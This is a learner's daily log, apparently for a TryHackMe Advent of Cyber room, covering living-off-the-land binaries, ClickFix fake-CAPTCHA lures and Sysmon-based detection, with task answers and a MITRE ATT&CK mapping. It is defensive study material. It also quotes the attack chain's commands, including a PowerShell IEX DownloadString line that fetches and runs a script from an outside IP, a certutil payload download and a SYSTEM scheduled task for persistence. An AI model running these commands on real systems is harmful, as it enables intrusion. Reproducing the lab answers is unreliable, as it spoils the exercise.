
---

## 📅 ২. `1-daily-learning/2026/December/day-18.md`

```markdown
# Daily Learning Log — Day 18

**Date:** 2026-12-18
**Platform:** TryHackMe
**Day:** Day 18
**Current Streak:** 18 Days 🔥

---

## 🕐 Today's Activities

| Room | Category | Status |
| :--- | :--- | :--- |
| AoC 2026 — Day 18: Homemade | LOTL / Sysmon / Threat Detection | ✅ Completed |

---

## 🎯 What I Learned

### Living Off the Land (LOTL)
- Attackers use **Microsoft-signed LOLBins** instead of custom malware.
- Reference: **LOLBAS** (Windows) / **GTFOBins** (Unix).
- Detection shifts from *"is file bad?"* → *"is good tool used abnormally?"*

### ClickFix Social Engineering
- Fake CAPTCHA copies a PowerShell command to clipboard.
- Victim pastes into **Win + R** and runs it themselves.
- No attachment, no exploit → evades mail gateway & AV.

### Sysmon Log Analysis
- Event ID **1** = Process Creation
- Event ID **3** = Network Connection
- Event ID **11** = File Created
- Decoded `-EncodedCommand` in **CyberChef**: Base64 → UTF-16LE decode.

### Attack Chain Observed
1. Phishing email → fake CAPTCHA → clipboard PowerShell
2. `explorer.exe` → `powershell.exe -w hidden -nop -enc <base64>`
3. `IEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')` — fileless
4. `certutil.exe -urlcache -split -f` → downloads `C:\Windows\stage2.exe`
5. `schtasks.exe` creates logon task running as `SYSTEM` for persistence

---

## 🧪 Practical Answers Summary

### Task 2
- Windows LOLBin catalog project → **`LOLBAS`**

### Task 3
- Parent of `powershell.exe` → **`explorer.exe`**
- Decoded URL → **`http://179.197.236.7/update.ps1`**
- Command running script in memory → **`IEX`**

### Task 4
- certutil abused flags → **`-urlcache -split -f`**
- File path on disk → **`C:\Windows\stage2.exe`**

### Task 5
- Persistence utility → **`schtasks.exe`**
- Task runs as → **`SYSTEM`**

---

## 🛠️ Tools Used
- Event Viewer (Sysmon `.evtx` files: `task3-logs.evtx`, `task4-logs.evtx`, `task5-logs.evtx`)
- CyberChef (From Base64 → UTF-16LE decode)
- LOLBAS / GTFOBins references

---

## 💡 Key Takeaways

- **Fileless ≠ Invisible:** No custom malware on disk, but Sysmon Event IDs 1/3/11 told the whole story.
- **High-Fidelity Detection Signals:**
  - `-enc` / `-EncodedCommand` → auto-decode & alert
  - `IEX` + `DownloadString` → malware staging
  - `certutil -urlcache -split -f` from external IP → malicious
  - `schtasks.exe` creating `SYSTEM` logon task → persistence
- **Least Privilege Matters:** Daily work under Administrator let payload inherit admin rights.
- **Behavior Over Hash:** Hunt TTPs, not just IOCs (Pyramid of Pain).

---

## 🔗 MITRE ATT&CK Mapping
- T1059.001 — PowerShell
- T1105 — Ingress Tool Transfer
- T1053.005 — Scheduled Task
- T1204.004 — User Execution (Copy & Paste)
- T1566 — Phishing

---

## ✅ Progress Checklist
- [x] AoC Day 18 Room Completed (100%)
- [x] Sysmon Log Analysis Documented
- [x] All Answers + Flags Captured
- [x] Commands & Steps Table Added
- [x] Daily Log Updated
- [x] Repository Updated
- [ ] Git Push
